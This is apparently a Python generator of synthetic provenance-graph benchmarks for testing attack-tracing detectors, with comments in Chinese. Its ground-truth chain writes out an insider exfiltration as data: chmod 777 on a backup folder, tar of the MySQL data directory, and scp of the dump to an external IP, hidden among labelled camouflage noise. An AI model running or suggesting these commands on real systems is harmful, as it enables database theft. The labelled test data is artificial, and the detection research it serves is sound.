import os, sys
sys.stdout.reconfigure(line_buffering=True)

import numpy as np
import networkx as nx
import pandas as pd
import pickle
import random

random.seed(42)
np.random.seed(42)

OUTPUT_DIR = os.path.dirname(os.path.abspath(__file__))

BASE_TIME = 1700000000.0  # 固定基准时间戳

# ============================================================
# Ground Truth 攻击链 P_gt  (6节点 / 5条边)
# 全部采用 Living-off-the-Land(LotL) 合法工具，无任何恶意软件特征
# 攻击者: whzx (外包运维) 会话标记 sess-ATK-777
# ============================================================
ATTACK_CHAIN_NODES = [
    {
        "node_id": "v1",
        "user": "whzx",
        "src_host": "terminal-01",
        "dst_host": "bastion-host",
        "action": "ssh_login",
        "command": "ssh whzx@bastion-host",
        "session_id": "sess-ATK-777",
        "entities": frozenset(["whzx", "bastion-host"]),
        "is_attack": True,
        "ts_offset": 0,       # 10:01:05
    },
    {
        "node_id": "v2",
        "user": "whzx",
        "src_host": "bastion-host",
        "dst_host": "4a-proxy",
        "action": "4a_connect",
        "command": "connect_4a_proxy via bastion-host port=22",
        "session_id": "sess-ATK-777",
        "entities": frozenset(["whzx", "bastion-host", "4a-proxy"]),
        "is_attack": True,
        "ts_offset": 247,     # 10:05:12
    },
    {
        "node_id": "v3",
        "user": "whzx",
        "src_host": "4a-proxy",
        "dst_host": "core-db",
        "action": "db_query",
        "command": "SELECT count(*) FROM core_db",
        "session_id": "sess-ATK-777",
        "entities": frozenset(["whzx", "4a-proxy", "core-db"]),
        "is_attack": True,
        "ts_offset": 688,     # 10:12:33
    },
    {
        "node_id": "v4",
        "user": "whzx",
        "src_host": "core-db",
        "dst_host": "localhost",
        "action": "permission_change",
        "command": "chmod 777 /tmp/backup",
        "session_id": "sess-ATK-777",
        "entities": frozenset(["whzx", "/tmp/backup"]),
        "is_attack": True,
        "ts_offset": 835,     # 10:15:00
    },
    {
        "node_id": "v5",
        "user": "whzx",
        "src_host": "localhost",
        "dst_host": "localhost",
        "action": "file_archive",
        "command": "tar -czvf /tmp/backup/dump.tar.gz /var/lib/mysql",
        "session_id": "sess-ATK-777",
        "entities": frozenset(["whzx", "/tmp/backup", "/var/lib/mysql"]),
        "is_attack": True,
        "ts_offset": 1037,    # 10:18:22
    },
    {
        "node_id": "v6",
        "user": "whzx",
        "src_host": "localhost",
        "dst_host": "external-ip:192.168.100.200",
        "action": "file_transfer",
        "command": "scp dump.tar.gz whzx@192.168.100.200:/tmp",
        "session_id": "sess-ATK-777",
        "entities": frozenset(["whzx", "/tmp/backup/dump.tar.gz", "external-ip"]),
        "is_attack": True,
        "ts_offset": 1140,    # 10:20:05
    },
]

ATTACK_EDGES = [("v1","v2"),("v2","v3"),("v3","v4"),("v4","v5"),("v5","v6")]
ATTACK_NODE_IDS = frozenset(n["node_id"] for n in ATTACK_CHAIN_NODES)

# 合法背景账号池
BG_USERS = [
    "admin01","admin02","ops-bot","svc-monitor",
    "devops01","devops02","db-admin","netops",
    "itops01","itops02","svc-backup","svc-audit",
]

# ============================================================
# 噪声生成函数
# ============================================================

def _pick_user(idx: int) -> str:
    """实体维度伪装: 30% 噪声由 whzx 发起（entity camouflage）"""
    if idx % 10 < 3:
        return "whzx"
    return BG_USERS[idx % len(BG_USERS)]


def _make_noise_session(user: str, idx: int) -> str:
    return f"sess-BG-{user}-{idx:05d}"


def _gen_noise_4a(idx: int, v2_time: float, lam: float) -> dict:
    """
    时间维度伪装 (Temporal Camouflage): 到达时间服从 Poisson 过程
    Δt ~ Exp(1/lam)，从 v2_time - 450s 开始累计注入
    """
    dt = np.random.exponential(1.0 / lam)
    user = _pick_user(idx)
    return {
        "node_id": f"noise_4a_{idx:05d}",
        "user": user,
        "src_host": f"terminal-{(idx % 50):02d}",
        "dst_host": "4a-proxy",
        "action": "ssh_login",
        "command": f"ssh {user}@bastion-host",
        "session_id": _make_noise_session(user, idx),
        "entities": frozenset([user, "bastion-host", "4a-proxy"]),
        "is_attack": False,
        "timestamp": v2_time - 450.0 + dt,
        "noise_type": "temporal_entity",
    }


def _gen_noise_db(idx: int, v3_time: float, lam: float) -> dict:
    """
    语义维度伪装 (Semantic Camouflage):
    查询命令与攻击中的 SELECT 高度相似，传统分析器无法区分
    """
    dt = np.random.exponential(1.0 / lam)
    user = _pick_user(idx)
    cmds = [
        f"SELECT * FROM monitor_log WHERE user='{user}' LIMIT 100",
        "SELECT count(*) FROM audit_log",
        f"SELECT department FROM auth_4a_log WHERE account_id='{user}'",
        "SELECT version()",
        f"SELECT * FROM ops_ticket WHERE assignee='{user}' AND status='open'",
    ]
    return {
        "node_id": f"noise_db_{idx:05d}",
        "user": user,
        "src_host": "4a-proxy",
        "dst_host": "core-db",
        "action": "db_query",
        "command": cmds[idx % len(cmds)],
        "session_id": _make_noise_session(user, idx),
        "entities": frozenset([user, "4a-proxy", "core-db"]),
        "is_attack": False,
        "timestamp": v3_time - 450.0 + dt,
        "noise_type": "semantic_temporal",
    }


def _gen_noise_archive(idx: int, v5_time: float) -> dict:
    """
    语义伪装归档噪声: tar 命令与攻击命令极度相似，但备份的是无害日志
    这是专门用来欺骗基于行为抽象的 WATSON 的
    """
    user = _pick_user(idx)
    cmds = [
        f"tar -czvf /var/log/nginx_access_{idx}.tar.gz /var/log/nginx",
        f"tar -czvf /tmp/ops_backup/audit_{idx}.tar.gz /var/log/audit",
        f"tar -czvf /backup/mysql_config_{idx}.tar.gz /etc/mysql",  # 注意: /etc/mysql 非 /var/lib/mysql
        f"tar -czvf /home/{user}/app_log_{idx}.tar.gz /opt/app/logs",
    ]
    return {
        "node_id": f"noise_arc_{idx:05d}",
        "user": user,
        "src_host": "localhost",
        "dst_host": "localhost",
        "action": "file_archive",
        "command": cmds[idx % len(cmds)],
        "session_id": _make_noise_session(user, idx),
        "entities": frozenset([user, "/var/log", "/tmp"]),
        "is_attack": False,
        "timestamp": v5_time + random.uniform(-120, 120),
        "noise_type": "semantic_archive",
    }


# ============================================================
# 主图构建函数
# ============================================================

def generate_provenance_graph(noise_ratio: int) -> tuple:
    """
    构建包含 LotL 攻击链 + 三维语义伪装噪声的溯源图。

    图结构说明:
      - noise_4a_i  →  v2   (4A 咽喉节点的大量上游并发登录)
      - v3           →  noise_db_i  (核心数据库的大量下游并发查询)
      - noise_arc_i  孤立节点 (时间窗口内与 v5 相似的归档操作)
      攻击链: v1 → v2 → v3 → v4 → v5 → v6

    Captain 后向BFS 路径: v6←v5←v4←v3←v2←{v1 + ALL noise_4a}
    → Captain FP = noise_ratio (全部来自 4A 咽喉节点上游爆炸)

    WATSON 双向时间窗口图:
    → WATSON FP = noise_4a + noise_db (双侧爆炸)

    LLM-Trace 语义剪枝:
    → 识别 session 不一致 + 语义不连贯 → FP ≈ 0
    """
    G = nx.DiGraph()

    v2_time = BASE_TIME + 247
    v3_time = BASE_TIME + 688
    v5_time = BASE_TIME + 1037

    # 1. 注入攻击链节点与边
    for nd in ATTACK_CHAIN_NODES:
        G.add_node(
            nd["node_id"],
            user=nd["user"],
            src_host=nd["src_host"],
            dst_host=nd["dst_host"],
            action=nd["action"],
            command=nd["command"],
            session_id=nd["session_id"],
            entities=nd["entities"],
            is_attack=True,
            timestamp=BASE_TIME + nd["ts_offset"],
        )
    for u, v in ATTACK_EDGES:
        G.add_edge(u, v, is_attack=True,
                   ts_u=G.nodes[u]["timestamp"],
                   ts_v=G.nodes[v]["timestamp"])

    # 2. 泊松到达率 λ (每秒事件数)
    lam = noise_ratio / 900.0

    # 3. 咽喉节点 v2 上游: noise_4a → v2  (O(k^d) 爆炸源头)
    for i in range(noise_ratio):
        nd = _gen_noise_4a(i, v2_time, lam)
        G.add_node(nd["node_id"], **{k: v for k, v in nd.items() if k != "node_id"})
        G.add_edge(nd["node_id"], "v2",
                   is_attack=False,
                   ts_u=nd["timestamp"],
                   ts_v=v2_time)

    # 4. 咽喉节点 v3 下游: v3 → noise_db  (WATSON 双向漫延的 FP 来源)
    for i in range(noise_ratio):
        nd = _gen_noise_db(i, v3_time, lam)
        G.add_node(nd["node_id"], **{k: v for k, v in nd.items() if k != "node_id"})
        G.add_edge("v3", nd["node_id"],
                   is_attack=False,
                   ts_u=v3_time,
                   ts_v=nd["timestamp"])

    # 5. 归档语义伪装节点 (孤立, WATSON 时间窗口内可连接到 v5)
    n_arc = max(10, noise_ratio // 100)
    for i in range(n_arc):
        nd = _gen_noise_archive(i, v5_time)
        G.add_node(nd["node_id"], **{k: v for k, v in nd.items() if k != "node_id"})

    return G, ATTACK_NODE_IDS


def main():
    noise_levels = [100, 300, 500, 1000, 3000, 5000, 10000]
    for nr in noise_levels:
        G, atk_ids = generate_provenance_graph(nr)
        out = os.path.join(OUTPUT_DIR, f"provenance_graph_{nr}.pkl")
        with open(out, "wb") as f:
            pickle.dump({"graph": G, "attack_ids": atk_ids, "noise_ratio": nr}, f)
        print(
            f"[noise_ratio={nr:>6d}] nodes={G.number_of_nodes():>7,d}  "
            f"edges={G.number_of_edges():>7,d}  "
            f"attack_nodes={len(atk_ids)}"
        )

    # 额外保存 noise_ratio=1000 的 CSV 供人工检视
    G, _ = generate_provenance_graph(1000)
    rows = [
        {
            "node_id": nid,
            "user": d.get("user"),
            "action": d.get("action"),
            "command": d.get("command", "")[:80],
            "session_id": d.get("session_id"),
            "timestamp": d.get("timestamp"),
            "is_attack": d.get("is_attack", False),
        }
        for nid, d in G.nodes(data=True)
    ]
    csv_path = os.path.join(OUTPUT_DIR, "provenance_logs_1000.csv")
    pd.DataFrame(rows).to_csv(csv_path, index=False, encoding="utf-8-sig")
    print(f"\nCSV saved → {csv_path}")
    print("Data generation complete.")


if __name__ == "__main__":
    main()
